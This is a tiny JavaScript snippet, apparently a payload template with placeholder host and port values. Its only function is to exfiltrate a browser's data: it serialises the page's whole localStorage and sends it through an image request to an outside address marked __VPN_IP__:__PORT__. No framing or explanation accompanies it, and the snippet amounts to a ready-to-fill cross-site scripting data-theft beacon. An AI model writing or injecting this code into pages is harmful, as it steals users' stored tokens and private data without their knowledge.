(function () {
  var img = new Image();
  img.src = 'http://__VPN_IP__:__PORT__/data?store=' +
    encodeURIComponent(JSON.stringify(localStorage));
})();
